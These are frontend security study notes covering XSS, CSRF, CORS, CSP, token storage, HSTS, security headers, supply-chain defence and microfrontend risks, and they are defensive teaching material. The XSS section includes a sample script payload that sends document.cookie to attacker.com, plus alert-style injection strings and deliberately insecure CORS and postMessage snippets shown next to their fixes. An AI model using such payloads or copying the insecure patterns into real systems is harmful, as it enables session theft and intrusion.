# Security Notes — Staff Engineer Level

## Q1) What are the three types of XSS, and how does each one work?

**Stored XSS** persists malicious script in a database or backend store. When another user loads the affected page, the server delivers the payload as part of the HTML response. A classic example is a comment field that stores `<script>document.location='https://attacker.com/?c='+document.cookie</script>` — every visitor who views that comment executes the attacker's script in their browser context. Stored XSS has the widest blast radius because a single injected payload can target all future visitors.

**Reflected XSS** does not persist server-side. The attacker crafts a URL where the payload lives in a query parameter or fragment, and the server echoes it back into the HTML response without sanitization. The victim must be tricked into visiting that URL (via phishing, a redirected link, etc.). Because the response changes per request, reflected XSS is harder to cache-detect and cannot be found by scanning stored data.

**DOM-based XSS** never reaches the server at all. The vulnerability exists entirely in client-side JavaScript that reads from an attacker-controlled source (e.g., `location.hash`, `document.referrer`, `postMessage` data) and writes it to a dangerous sink (e.g., `innerHTML`, `eval`, `document.write`, `setTimeout` with a string). The server response is benign; the browser's own scripting creates the vulnerability. Tools like static analysis linters and runtime taint tracking (Trusted Types) are necessary to detect DOM XSS because network-layer scanners never see the attack.

```js
// DOM-based XSS — attacker sets location.hash to <img src=x onerror=alert(1)>
const name = location.hash.slice(1);         // attacker-controlled source
document.getElementById("greeting").innerHTML = "Hello " + name; // dangerous sink

// Safe alternative — use textContent for plain text
document.getElementById("greeting").textContent = "Hello " + name;

// When HTML is truly needed — sanitize with DOMPurify
import DOMPurify from "dompurify";
document.getElementById("greeting").innerHTML = DOMPurify.sanitize(name);
```

**Why React helps — but does not eliminate the risk.** React's JSX escapes all interpolated values by default before writing to the DOM — `{userInput}` renders as text, not HTML. This eliminates most stored and reflected XSS paths. However, `dangerouslySetInnerHTML` bypasses all JSX escaping, and DOM-based XSS can still occur when you manipulate the DOM directly via `refs`, integrate third-party libraries that write raw HTML, or dynamically build `href`/`src` attributes with user input (`javascript:` URI).

```jsx
// React escapes this — safe
<div>{userComment}</div>

// dangerouslySetInnerHTML — bypasses all escaping
<div dangerouslySetInnerHTML={{ __html: userComment }} />
// Always sanitize before passing to dangerouslySetInnerHTML
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(userComment) }} />

// href injection — javascript: URI is not a React concern
const url = userInput; // attacker sets this to "javascript:alert(1)"
<a href={url}>click</a> // still dangerous in React
// Fix: validate URL scheme before rendering
const safeUrl = /^https?:\/\//i.test(url) ? url : "#";
<a href={safeUrl}>click</a>
```

### Staff-level note
At org scale, the highest-value XSS control is enforcing Trusted Types via CSP (`require-trusted-types-for 'script'`) — it turns DOM XSS sinks into hard type errors rather than silent vulnerabilities, and forces all raw HTML assignments through audited factories. Pair this with a code review gate on `dangerouslySetInnerHTML` usage (automated via ESLint `no-danger` rule) and a mandatory DOMPurify wrapper utility that teams must import rather than calling raw `innerHTML`. These architectural controls mean individual developer mistakes cannot introduce DOM XSS — the platform prevents the class of error.

### Quick recall
- Stored: persisted in DB, executes on every page load for future visitors.
- Reflected: in URL, requires tricking user into visiting a crafted link.
- DOM-based: never touches server, source-to-sink in client JS.
- React escapes JSX by default; `dangerouslySetInnerHTML` and `href` construction bypass it.
- Sanitize with DOMPurify when raw HTML is unavoidable.
- Enforce Trusted Types via CSP to make DOM sinks type-safe.

---

## Q2) How does CSRF work and what does SameSite actually protect against?

**CSRF (Cross-Site Request Forgery)** abuses the browser's automatic cookie attachment. When a user is authenticated on `bank.example.com`, visiting a malicious page on `attacker.com` that sends a `POST` to `bank.example.com/transfer` will cause the browser to automatically attach the victim's session cookie to that request — making it appear authenticated to the server. The attacker does not need to read the response, extract a token, or know the user's credentials. They just need the victim's authenticated session to exist and the target endpoint to trust cookies alone.

The `SameSite` cookie attribute restricts when the browser will attach a cookie to cross-site requests:

- **`SameSite=Strict`**: Cookie is never sent on cross-site requests of any kind, including top-level navigations from an external link. Strongest CSRF protection, but can break OAuth flows, external email links that land on authenticated pages, and SSO redirects.
- **`SameSite=Lax`** (modern browser default when not specified): Cookie is sent on top-level GET navigations (user clicks a link) but not on cross-site subrequests — POST forms, XHR, fetch, image loads from other origins. Blocks most CSRF attack patterns while preserving most legitimate flows.
- **`SameSite=None`**: Cookie is sent on all cross-site requests. Must be paired with `Secure`. Required for third-party cookies in embedded iframes, OAuth redirects with cross-origin cookies, and cross-site API calls. Requires explicit CSRF mitigation since browser no longer provides protection.

```
# Secure baseline cookie setup
Set-Cookie: session=<token>; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
```

SameSite is a browser-enforced guardrail, not a server-side control. It can be bypassed on old browsers (iOS 12 Safari treated `None` as `Strict` in a way that confused developers), it may not apply in subdomain attacks (two apps on different subdomains of the same eTLD+1 may be treated as same-site by some browsers), and it offers no protection against the server's own JavaScript making requests (attacker-controlled scripts running via XSS bypass SameSite entirely). This is why layered controls remain necessary.

### Staff-level note
At org level, audit every cookie set across the platform to confirm SameSite, HttpOnly, and Secure are present and correct — not just the primary session cookie. Tracking pixels, analytics cookies, third-party embeds, and OAuth flow cookies all represent CSRF surface if misconfigured. Automate this check via a security scanner or custom CI step that reads `Set-Cookie` headers from staging responses and fails the build if any session-class cookie is missing required attributes.

### Quick recall
- CSRF: forges requests using auto-attached cookies; attacker never reads the response.
- `Strict`: strongest, may break external redirect flows and OAuth.
- `Lax`: good default, blocks subrequest CSRF, allows top-level GET navigation.
- `None`: cross-site allowed; requires `Secure` and explicit CSRF controls.
- SameSite is browser-enforced — does not protect against XSS-originated requests.

---

## Q3) Why do CSRF tokens still matter even when SameSite is enabled?

Defense in depth. SameSite is a browser behavior — you cannot verify or control it server-side. Old browser versions, misconfigured proxies, some browser extensions, and future spec changes can all create gaps. A server cannot confirm from the incoming request whether SameSite semantics were applied by the client.

Anti-CSRF tokens provide an independent server-verifiable proof that a request originated from a page your server rendered. The token is embedded in the HTML form or response (via a cookie readable by JavaScript, paired with a header), and the server validates that the submitted token matches what it issued. An attacker cannot forge this because the same-origin policy prevents cross-origin JavaScript from reading your page's content or your readable cookies — only your own JavaScript can retrieve and attach the token.

The strongest CSRF defense is a three-layer stack: `SameSite=Lax` on the session cookie (browser guard), a CSRF token submitted as a custom header or form field (server-side proof), and `Origin`/`Referer` header validation server-side (blocks requests that lack a legitimate source header). Each layer covers failure modes of the others.

```js
// Double-submit cookie pattern (stateless CSRF token)
// Server sets: Set-Cookie: csrf-token=<random>; Secure; SameSite=Strict; Path=/
// (Not HttpOnly — JS must be able to read this specific cookie)

// Client reads cookie and sends it as a header
function getCsrfToken() {
  return document.cookie
    .split("; ")
    .find(row => row.startsWith("csrf-token="))
    ?.split("=")[1];
}

// Axios global interceptor — attach CSRF token to all mutating requests
axios.interceptors.request.use(config => {
  if (["post", "put", "patch", "delete"].includes(config.method)) {
    config.headers["X-CSRF-Token"] = getCsrfToken();
  }
  return config;
});

// Server validates: session cookie value must match X-CSRF-Token header value
```

```js
// Origin header validation — server-side middleware
function validateOrigin(req, res, next) {
  const origin = req.headers.origin || req.headers.referer;
  const allowedOrigins = ["https://app.example.com"];
  if (["POST", "PUT", "PATCH", "DELETE"].includes(req.method)) {
    if (!origin || !allowedOrigins.some(o => origin.startsWith(o))) {
      return res.status(403).json({ error: "Invalid origin" });
    }
  }
  next();
}
```

### Staff-level note
CSRF token implementation is often hidden inside a framework (Rails' `protect_from_forgery`, Django's `{% csrf_token %}`) and teams assume it's "handled." At Staff level, verify it's actually enforced on all state-mutating API endpoints — not just form submissions. JSON API endpoints called from SPAs are frequently exempt from framework CSRF middleware by default (they receive `Content-Type: application/json` which some frameworks skip CSRF checks for). Review and test explicitly.

### Quick recall
- CSRF token: server issues, client submits, server validates — proof request came from your page.
- SameSite alone is insufficient: browser-only control, old browsers, subdomain edge cases.
- Double-submit cookie pattern: session cookie + readable JS cookie + header value must match.
- Always validate `Origin`/`Referer` server-side as an additional layer.
- JSON APIs need CSRF protection too — framework defaults may not cover them.

---

## Q4) How does CORS work, and what are the most dangerous misconfigurations?

**CORS (Cross-Origin Resource Sharing)** is a browser security mechanism that restricts which origins can read responses from a different origin's server. Browsers enforce the same-origin policy by default — JavaScript on `app.example.com` cannot read a response from `api.other.com` unless `api.other.com` explicitly permits it via CORS headers.

A **simple request** (GET/POST with certain content types) is sent directly, and the browser checks the `Access-Control-Allow-Origin` header in the response before handing the data to JavaScript. A **preflight request** (OPTIONS) is sent first for non-simple requests (DELETE, PUT, custom headers, `application/json`) to ask the server if the actual request is allowed. The preflight result is cached per `Access-Control-Max-Age`. If the server does not respond correctly to the preflight, the browser blocks the actual request entirely — the network request still happens on the server, but the browser withholds the response from JavaScript.

```
# Preflight request from browser
OPTIONS /api/data HTTP/1.1
Origin: https://app.example.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: Content-Type, Authorization

# Server response — granting permission
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Max-Age: 86400
Vary: Origin
```

**Credentials mode** (`credentials: "include"` on fetch, or `withCredentials: true` on XHR) causes the browser to send cookies and auth headers with cross-origin requests. For this to work, the server must respond with `Access-Control-Allow-Credentials: true` AND `Access-Control-Allow-Origin` must be a specific origin — not the wildcard `*`. Using `*` with credentials mode causes the browser to block the response.

**Dangerous misconfigurations:**

```js
// CRITICAL: Origin reflection without validation
// Server blindly mirrors the request Origin header back
const requestOrigin = req.headers.origin;
res.setHeader("Access-Control-Allow-Origin", requestOrigin); // allows ANY origin
res.setHeader("Access-Control-Allow-Credentials", "true");
// Any site can now make credentialed requests to your API

// Safe: validate against an explicit allowlist
const ALLOWED_ORIGINS = new Set([
  "https://app.example.com",
  "https://admin.example.com",
]);
const origin = req.headers.origin;
if (ALLOWED_ORIGINS.has(origin)) {
  res.setHeader("Access-Control-Allow-Origin", origin);
  res.setHeader("Vary", "Origin"); // essential — tells CDN responses differ by origin
}

// DANGEROUS: wildcard with credentials
// Access-Control-Allow-Origin: *
// Access-Control-Allow-Credentials: true
// Browsers block this — but some server frameworks silently fall back to non-credentialed
// behavior, opening data exposure to unauthenticated cross-origin reads
```

**The `Vary: Origin` header is mandatory** whenever you dynamically set `Access-Control-Allow-Origin` based on the incoming origin. Without it, a CDN or proxy may cache the response from one origin's preflight and serve it to a different origin, either incorrectly blocking legitimate requests or incorrectly allowing unauthorized ones.

### Staff-level note
The most common production CORS security bug is origin reflection with no allowlist — often introduced when a developer needs to unblock a new environment quickly and sets the server to mirror back whatever origin the request came from. This is indistinguishable from allowing all origins when `credentials: true` is also set. Enforce CORS configuration through centralized middleware that reads from an environment-managed allowlist, not scattered per-route headers. Make the allowlist auditable and require review for any changes.

### Quick recall
- CORS is browser-enforced — server still receives the request; browser withholds the response.
- Preflight (OPTIONS) fires for non-simple requests; result is cached per `Access-Control-Max-Age`.
- `credentials: "include"` requires explicit origin (not `*`) and `Allow-Credentials: true`.
- Never reflect `Origin` back without validating against an allowlist.
- Always set `Vary: Origin` when the response varies by origin — prevents CDN cache poisoning.

---

## Q5) How does Content Security Policy work, and how do you deploy it without breaking existing code?

**CSP (Content Security Policy)** is an HTTP response header that tells the browser which sources are allowed to load each type of resource. It is one of the strongest XSS mitigations available because even if an attacker injects a `<script>` tag, the browser refuses to execute it if the source is not on the allowlist.

Key directives:
- `default-src`: Fallback for any directive not explicitly set.
- `script-src`: Controls JavaScript sources. This is the most important directive for XSS mitigation.
- `style-src`: Controls CSS sources.
- `img-src`: Controls image sources.
- `connect-src`: Controls fetch, XHR, WebSocket, EventSource destinations.
- `frame-ancestors`: Controls which origins can embed this page in an iframe — supersedes `X-Frame-Options`.
- `form-action`: Controls where forms can submit — prevents form hijacking even without script execution.
- `base-uri`: Prevents `<base>` tag injection which can reroute all relative URLs.
- `upgrade-insecure-requests`: Automatically upgrades HTTP resource requests to HTTPS.

**Nonce-based CSP** is the recommended modern approach for inline scripts. The server generates a cryptographically random nonce per request and adds it both to the CSP header and to any `<script>` tags that need to execute:

```js
// Server (Express) — generate nonce per request
const crypto = require("crypto");

app.use((req, res, next) => {
  res.locals.nonce = crypto.randomBytes(16).toString("base64");
  res.setHeader(
    "Content-Security-Policy",
    `default-src 'self'; ` +
    `script-src 'self' 'nonce-${res.locals.nonce}' https://cdn.example.com; ` +
    `style-src 'self' 'nonce-${res.locals.nonce}'; ` +
    `img-src 'self' data: https:; ` +
    `connect-src 'self' https://api.example.com; ` +
    `frame-ancestors 'none'; ` +
    `base-uri 'self'; ` +
    `form-action 'self'; ` +
    `upgrade-insecure-requests`
  );
  next();
});

// HTML template — nonce attribute on trusted inline scripts
// <script nonce="<%= nonce %>">/* inline script */</script>
```

**Hash-based CSP** works when the inline script content is static and known at build time. You compute the SHA-256 hash of the script content and include it in the CSP. This is common for SSG (static site generation) where the inline script cannot change per request:

```
Content-Security-Policy: script-src 'sha256-<base64-encoded-sha256-of-script-content>'
```

**Deploying without breaking existing code — the Report-Only workflow:**

```
# Phase 1: Report-Only — observe without enforcing
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; report-uri /csp-violations

# Phase 2: Fix violations found in Phase 1
# Move inline scripts to external files, add nonces, replace eval() usages, whitelist CDNs

# Phase 3: Enforce — switch header, keep report-uri to catch regressions
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{nonce}'; report-uri /csp-violations
```

Violation reporting endpoint receives JSON bodies. Pipe them into your logging stack to analyze trends before enforcement and to alert on violations after enforcement (which may indicate active attack attempts).

### Staff-level note
The most common CSP failure mode is starting with `unsafe-inline` and `unsafe-eval` to unblock legacy code, intending to remove them later — and they never get removed. At org level, structure the migration as a phased project: Report-Only across all apps first, create a violation dashboard, assign ownership of fixing violations per team, enforce a deadline, then flip to enforcement. Make `unsafe-inline` in `script-src` a CI build warning and track it over time. Nonce-based CSP requires server-side rendering to work; for fully static SPAs, use hash-based CSP or adopt Trusted Types as a complementary control.

### Quick recall
- CSP is a whitelist of allowed resource sources — injected scripts from unlisted sources are blocked.
- `script-src` with nonces or hashes is the XSS mitigation — blocks inline/injected scripts.
- `frame-ancestors 'none'` blocks clickjacking.
- Deploy with `Content-Security-Policy-Report-Only` first — collect violations without breaking the app.
- Never leave `unsafe-inline` as a permanent policy — it defeats script-src protection entirely.
- `report-uri` violations after enforcement = potential active XSS attempts.

---

## Q6) What is the right way to store authentication tokens in the browser?

There is no risk-free storage option — each approach shifts the threat profile. The correct answer is always "it depends on your threat model."

**`localStorage` and `sessionStorage`** are fully accessible to any JavaScript running on the same origin. A single XSS vulnerability — even in a third-party analytics or chat widget script — can call `localStorage.getItem("token")` and exfiltrate it silently. The token can then be replayed from any machine, from any IP, indefinitely until it expires or is revoked. CSRF risk is low because `localStorage` values are not automatically attached to cross-origin requests.

**HttpOnly cookies** cannot be read by JavaScript at all (`document.cookie` returns nothing for HttpOnly cookies). This removes the XSS exfiltration vector entirely. The risk shifts to CSRF — cookies are automatically attached to same-origin and (without SameSite) cross-site requests. Combining `HttpOnly` with `SameSite=Lax` and CSRF tokens closes most of the CSRF surface. This is the strongest practical approach for most production applications.

**In-memory storage** (a JavaScript module-level variable) is safer than `localStorage` against XSS because the token exists only in the current page's memory, not in a persistent store accessible via the `localStorage` API. But tokens are lost on page refresh, requiring re-authentication or a silent token refresh mechanism using a long-lived refresh token stored in an HttpOnly cookie. This is complex to implement correctly but is used in high-security applications.

```
# Baseline auth cookie — the minimum required flags
Set-Cookie: access_token=<jwt>; HttpOnly; Secure; SameSite=Lax; Path=/api; Max-Age=900

# Refresh token — longer lived, more restricted path
Set-Cookie: refresh_token=<opaque>; HttpOnly; Secure; SameSite=Strict; Path=/api/auth/refresh; Max-Age=604800
```

**The BFF (Backend for Frontend) pattern** is the strongest architecture for high-security applications. The BFF is a server-side layer owned by the frontend team. It handles the OAuth flow, exchanges authorization codes for tokens, and stores tokens server-side. The browser only holds a session cookie to the BFF. Access tokens never reach the browser at all. The BFF proxies API calls, attaching tokens server-side. This eliminates the token storage problem in the browser entirely.

**Token refresh strategy**: issue short-lived access tokens (15 minutes) and long-lived refresh tokens (7 days) stored in an HttpOnly `SameSite=Strict` cookie at a restricted path. On expiry, silently call the refresh endpoint. Implement **refresh token rotation**: each use of a refresh token issues a new one and invalidates the old one. If the old token is used again (replay attack), invalidate the entire token family server-side — a reliable signal of token theft.

```js
// Token refresh with rotation detection
async function refreshAccessToken() {
  const res = await fetch("/api/auth/refresh", {
    method: "POST",
    credentials: "include", // sends HttpOnly refresh token cookie
  });

  if (res.status === 401) {
    // Refresh token reuse detected — server invalidated the family
    // Force full re-authentication
    logout();
    return;
  }

  const { accessToken } = await res.json();
  return accessToken; // store in memory only
}
```

### Staff-level note
The BFF pattern adds a backend service that the frontend team must own, deploy, and scale. At Staff level, evaluate whether the security gain justifies the operational complexity for your specific threat model. For consumer apps with third-party scripts and high XSS surface, BFF is worth it. For internal tooling with a tight CSP and no third-party scripts, HttpOnly + SameSite + CSRF tokens may be sufficient. The more dangerous mistake is adopting localStorage tokens for SPAs without a strong CSP and XSS prevention story — that combination is difficult to defend in a security review.

### Quick recall
- `localStorage`: XSS-vulnerable (any JS can read it), low CSRF risk.
- HttpOnly cookie: XSS-safe (JS cannot read), CSRF risk — mitigate with SameSite + CSRF tokens.
- In-memory: safest against XSS, requires separate refresh mechanism, lost on refresh.
- BFF: tokens never reach browser — strongest architecture, highest complexity.
- Refresh token rotation: detect replay attacks by invalidating token family on reuse.
- Cookie flags baseline: `HttpOnly; Secure; SameSite=Lax; Path=/<restricted>`.

---

## Q7) What is HTTPS, why does HSTS matter, and what is the preload list?

**HTTPS** encrypts all data in transit between client and server using TLS, preventing network-layer eavesdropping, man-in-the-middle (MITM) interception, and content injection by intermediaries (ISPs, public Wi-Fi). For security-sensitive applications, HTTPS is the baseline — not a feature. Cookies marked `Secure` are only sent over HTTPS connections, so HTTP access to your app also silently drops all auth cookies, breaking authentication and creating unpredictable behavior.

**The HSTS problem**: On a user's very first visit to your domain, or after clearing browser state, the browser may attempt an HTTP connection before being redirected to HTTPS. This initial unencrypted request is vulnerable to SSL stripping attacks — an attacker intercepts the HTTP request before the redirect and serves a malicious HTTP page instead. The user's browser never initiates HTTPS; the attacker downgrades the connection silently.

**HSTS (`Strict-Transport-Security`)** solves this for subsequent visits. On the first HTTPS response, the server tells the browser: "For the next N seconds, only ever contact this domain over HTTPS — do not even attempt HTTP." The browser enforces this client-side, upgrading all future requests to HTTPS before they leave the device.

```
# HSTS header
Strict-Transport-Security: max-age=63072000; includeSubDomains; preload

# max-age=63072000 → 2 years (recommended minimum for preload eligibility)
# includeSubDomains → applies to all subdomains — requires ALL subdomains to support HTTPS
# preload → signals intent to be included in browser preload lists
```

**The HSTS preload list** (maintained by Google, shipped in Chrome, Firefox, Safari, Edge) contains domains that browsers will always contact over HTTPS — even on the very first visit, before any HTTPS response has ever been seen. This eliminates the bootstrap vulnerability entirely. Submission requires `max-age` ≥ 1 year, `includeSubDomains`, and the `preload` directive, and all subdomains must support HTTPS. Removal from the preload list takes months — do not add the `preload` directive unless you are committed to HTTPS-only indefinitely for the entire domain and all subdomains.

```
# Verify HSTS preload status
https://hstspreload.org/?domain=example.com

# Submit to preload list (one-way door — plan accordingly)
https://hstspreload.org/
```

### Staff-level note
HSTS with `includeSubDomains` is an all-or-nothing commitment for your entire domain tree. Before enabling it, audit every subdomain — including staging environments, internal tools, and legacy systems — to confirm HTTPS works correctly on all of them. A misconfigured subdomain that only serves HTTP will become inaccessible to users after HSTS takes effect. At org level, the safest deployment path is: enable HSTS with a short `max-age` first (e.g., `max-age=300`), monitor for problems over several weeks, then gradually increase `max-age` toward the 2-year value required for preload submission.

### Quick recall
- HTTPS encrypts transit; required for `Secure` cookie flag to work.
- HSTS: after first HTTPS visit, browser never attempts HTTP for `max-age` seconds.
- `includeSubDomains`: applies to all subdomains — audit them before enabling.
- Preload list: HTTPS-only before first visit — eliminates SSL-stripping bootstrap window.
- Preload is permanent — do not submit unless all subdomains support HTTPS indefinitely.

---

## Q8) What are the high-value security headers beyond HSTS and CSP?

Security headers are a low-cost, high-signal layer of defense. Most can be configured at the CDN or reverse proxy level and applied globally without touching application code.

**`X-Content-Type-Options: nosniff`** prevents MIME-type sniffing attacks. Without it, browsers attempt to infer content type from file content even if the server specifies otherwise. An attacker who can upload a file that looks like a script can get it executed even if it's served as `text/plain`. With `nosniff`, the browser trusts only the declared `Content-Type`.

**`X-Frame-Options`** (legacy) and **`frame-ancestors`** in CSP (modern) prevent clickjacking — attacks where your page is embedded in an invisible iframe and user clicks are hijacked. Use `frame-ancestors 'none'` in CSP where no embedding is needed; use `frame-ancestors 'self'` to allow same-origin embeds; `X-Frame-Options: DENY` is the backwards-compatible fallback for older browsers. CSP `frame-ancestors` supersedes `X-Frame-Options` in supporting browsers.

**`Referrer-Policy`** controls how much of the current URL is sent in the `Referer` header to other origins. URLs often contain sensitive information (user IDs, session tokens in query strings, internal path structures). `strict-origin-when-cross-origin` is the recommended value: sends full URL for same-origin requests, sends only the origin (no path/query) for cross-origin requests, and sends nothing when downgrading from HTTPS to HTTP.

**`Permissions-Policy`** (formerly `Feature-Policy`) restricts which browser APIs are available in the page and in embedded iframes. Limits the damage if a script is compromised — an attacker cannot access camera, microphone, or geolocation if the policy has already disabled them.

**`Cross-Origin-Opener-Policy` (COOP)** and **`Cross-Origin-Embedder-Policy` (COEP)** are required to enable `SharedArrayBuffer` and high-precision timers (needed for WebAssembly threads and Spectre mitigations). They also prevent cross-origin popups from accessing your window via `window.opener`.

```
# Comprehensive security header set
Strict-Transport-Security: max-age=63072000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{nonce}'; frame-ancestors 'none'; base-uri 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=()
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Embedder-Policy: require-corp
```

```js
// Express middleware to apply security headers globally
const helmet = require("helmet");

app.use(helmet({
  contentSecurityPolicy: false, // configure separately with nonces
  hsts: { maxAge: 63072000, includeSubDomains: true, preload: true },
  referrerPolicy: { policy: "strict-origin-when-cross-origin" },
  permittedCrossDomainPolicies: false,
}));
```

### Staff-level note
Apply security headers at the infrastructure layer (CDN, reverse proxy) rather than per-application middleware so they cannot be accidentally removed during an app deployment or forgotten in a new service. Use `securityheaders.com` as a quick audit tool — pipe it into your CI to generate a header grade report. The most commonly missed header in SPAs served from CDNs is CSP, because CDNs often serve static HTML without access to server-side nonce generation. Solve this either by using hash-based CSP for static scripts or by routing HTML through a lightweight server-side layer that injects nonces.

### Quick recall
- `X-Content-Type-Options: nosniff`: prevents MIME-type sniffing for uploaded file attacks.
- `frame-ancestors 'none'` in CSP: clickjacking protection (supersedes `X-Frame-Options`).
- `Referrer-Policy: strict-origin-when-cross-origin`: strips path/query from cross-origin `Referer`.
- `Permissions-Policy`: restricts camera, mic, geolocation access — limits blast radius of compromised scripts.
- COOP + COEP: required for `SharedArrayBuffer`, also isolates browsing context from opener.
- Apply at infra layer (CDN/proxy) for universal coverage.

---

## Q9) How do you secure frontend dependencies and defend against supply chain attacks?

**The supply chain threat**: The `node_modules` tree of a modern frontend project contains hundreds or thousands of packages from thousands of different maintainers. A supply chain attack compromises one of those packages — through maintainer account takeover, a malicious publish, or a typosquatting package with a similar name — and the malicious code executes in your CI pipeline (build-time attack) or in your users' browsers (runtime attack). High-profile incidents (event-stream, ua-parser-js, node-ipc, colors/faker) show this is an active, real threat.

**Lockfiles are your first defense.** `package-lock.json` or `yarn.lock` pins the exact version and content hash of every package in the dependency tree. Never delete or gitignore lockfiles. Commit lockfile changes in their own PR so they are reviewed. Enable lockfile integrity checking in CI (`npm ci` instead of `npm install` — `npm ci` fails if `package-lock.json` is out of sync with `package.json`).

```bash
# npm ci — strict mode: fails if lockfile is out of sync, deletes node_modules first
npm ci

# npm audit — scan for known vulnerabilities (CVEs) in dependency tree
npm audit

# npm audit --audit-level=high — fail CI only on high+ severity
npm audit --audit-level=high

# Check for packages with known malicious publishes
npx is-website-vulnerable https://yourapp.example.com
```

**`npm audit`** compares your dependency tree against the npm advisory database. Run it in CI and fail the build on high/critical severity findings. `npm audit fix` automatically updates vulnerable packages to patched versions within semver range. `npm audit fix --force` upgrades beyond semver ranges — review the changes manually, as they may introduce breaking changes.

**Subresource Integrity (SRI)** validates that a CDN-hosted resource has not been tampered with. The browser computes a hash of the fetched content and compares it against the hash in the `integrity` attribute. If they do not match, the resource is blocked.

```html
<!-- SRI on externally hosted scripts -->
<script
  src="https://cdn.example.com/react.production.min.js"
  integrity="sha384-<base64-hash>"
  crossorigin="anonymous"
></script>

<!-- Generate SRI hash -->
<!-- openssl dgst -sha384 -binary react.production.min.js | openssl base64 -A -->
<!-- Or use: https://www.srihash.org -->
```

**Automated scanning tools**: Dependabot (GitHub) and Snyk automatically open PRs when vulnerabilities are disclosed in your dependencies. Enable them on all repositories. Snyk also scans for license compliance issues, which matters for open-source redistribution.

**Minimize dependency surface**: before adding any new package, evaluate it by checking: download volume trends (sudden drops may indicate abandonware), last publish date, number of maintainers, and whether you could write the functionality yourself in under 50 lines. The `bundlephobia.com` and `packagephobia.com` tools show size and dependency count. Avoid packages with dozens of transitive dependencies for trivial utilities.

### Staff-level note
At org level, implement a private npm registry (Artifactory, Verdaccio, npm Enterprise) that proxies public packages and caches them after a security scan. This gives you a layer of control between the public registry and your CI — you can block a specific package version org-wide immediately when a malicious publish is detected, without waiting for teams to update their `package.json`. Combine with automated dependency update PRs (Dependabot or Renovate) configured to auto-merge patch updates that pass CI, and require human review for minor/major changes.

### Quick recall
- Lockfiles: pin exact versions and hashes — always commit, never delete.
- `npm ci`: strict mode — fails on lockfile mismatch, reproducible installs.
- `npm audit`: CVE scan — run in CI, fail on high/critical severity.
- SRI: hash-validates CDN resources before execution — critical for any externally hosted script.
- Dependabot/Snyk: automate vulnerability PR notifications across repositories.
- Private npm registry: org-level quarantine capability for malicious publishes.

---

## Q10) What are the security-specific challenges in Microfrontend architectures?

MFE architectures introduce security surface areas that do not exist in monolithic SPAs. When multiple independently deployed applications compose at runtime in the same browser tab, they share an origin context, and trust boundaries between them are often underspecified.

**Shared dependency risks.** Module federation allows host and remotes to share dependencies (e.g., a single React instance). If a remote app loads a compromised version of a shared dependency, it executes in the same origin context and can read all cookies, `localStorage`, and DOM state. The host has no sandbox isolation against remote code — they share the same `window` and origin. Version mismatches in shared dependencies can also cause subtle XSS vectors if an older version of a sanitization library (e.g., DOMPurify) is resolved for one team's bundle.

```js
// webpack.config.js — Module Federation shared config
// Be explicit about required versions to prevent downgrade attacks
module.exports = {
  plugins: [
    new ModuleFederationPlugin({
      shared: {
        react: {
          singleton: true,
          requiredVersion: "^18.0.0",
          strictVersion: true, // reject incompatible versions instead of silently loading both
        },
        "dompurify": {
          singleton: true,
          requiredVersion: "^3.0.0",
          strictVersion: true,
        },
      },
    }),
  ],
};
```

**Cross-origin remote loading.** When a remote module is loaded from a different origin (e.g., `https://team-b.example.com/remoteEntry.js`), the host is executing arbitrary code from that origin. Compromising the remote's CDN or deploy pipeline gives an attacker arbitrary script execution in the host's context. Mitigations: load remotes only from the same domain or a trusted subdomain, enforce SRI on remote entry URLs where possible, and validate remote manifest integrity at startup.

```js
// Load remote with integrity check at runtime
async function loadRemoteWithIntegrity(url, expectedHash) {
  const res = await fetch(url);
  const content = await res.text();
  // Verify hash matches known-good manifest
  const actualHash = await computeSHA256(content);
  if (actualHash !== expectedHash) {
    throw new Error(`Remote integrity check failed for ${url}`);
  }
  // Dynamically inject verified script
  return new Function(content)();
}
```

**`postMessage` validation.** Cross-origin communication between shell and micro-apps, or between iframed apps, uses `postMessage`. Every `message` event listener must validate: (1) the `event.origin` matches an expected allowlist, and (2) the message structure matches a defined schema. Failing to validate origin allows any page on the internet to send messages to your app and trigger state changes or navigation.

```js
// Unsafe — no origin validation
window.addEventListener("message", (event) => {
  handleAction(event.data); // any origin can trigger this
});

// Safe — strict origin and schema validation
const TRUSTED_ORIGINS = new Set([
  "https://app.example.com",
  "https://checkout.example.com",
]);

window.addEventListener("message", (event) => {
  // 1. Validate origin
  if (!TRUSTED_ORIGINS.has(event.origin)) return;

  // 2. Validate message structure (use zod, yup, or manual checks)
  const parsed = MessageSchema.safeParse(event.data);
  if (!parsed.success) return;

  handleAction(parsed.data);
});

// Sender — always specify target origin explicitly
iframe.contentWindow.postMessage(
  { type: "NAVIGATE", path: "/checkout" },
  "https://checkout.example.com" // NEVER use "*" for sensitive messages
);
```

**Shared state security.** If micro-apps communicate via `localStorage` events, a compromised remote can read or poison shared state. Use scoped event buses through a controlled host API rather than direct `localStorage` access from remotes. Remotes should receive only the data they need via props or a controlled event protocol — not raw access to the full application state.

**CSP complexity in MFE.** A single CSP applies to the entire page. When multiple teams own different micro-apps, all of their CDN origins, API endpoints, and inline scripts must be included in one CSP managed by the host team. This creates coordination overhead and a risk that teams add `unsafe-inline` to unblock themselves. Solve this with a shared CSP governance process and automated tests that verify each team's remote loads within the declared CSP without violations.

### Staff-level note
The architectural premise of Module Federation — that remote code is trusted enough to execute in the host's origin without sandboxing — means your MFE security posture is only as strong as your weakest remote team's security practices. At Staff/Architect level, define a formal MFE security contract: which CDN domains are approved for hosting remote entries, how CI/CD pipelines for remotes are locked down, what the vulnerability SLA is for each team, and how a compromised remote gets quarantined without taking down the entire shell. Treat each remote as a third-party dependency — with the same scrutiny you'd apply to an npm package — not as internal trusted code.

### Quick recall
- Module federation: all remotes execute in the host's origin — no sandboxing between micro-apps.
- `strictVersion: true` on shared dependencies: prevents downgrade to vulnerable versions.
- Cross-origin remote entry loading: use SRI or runtime integrity checks to detect tampering.
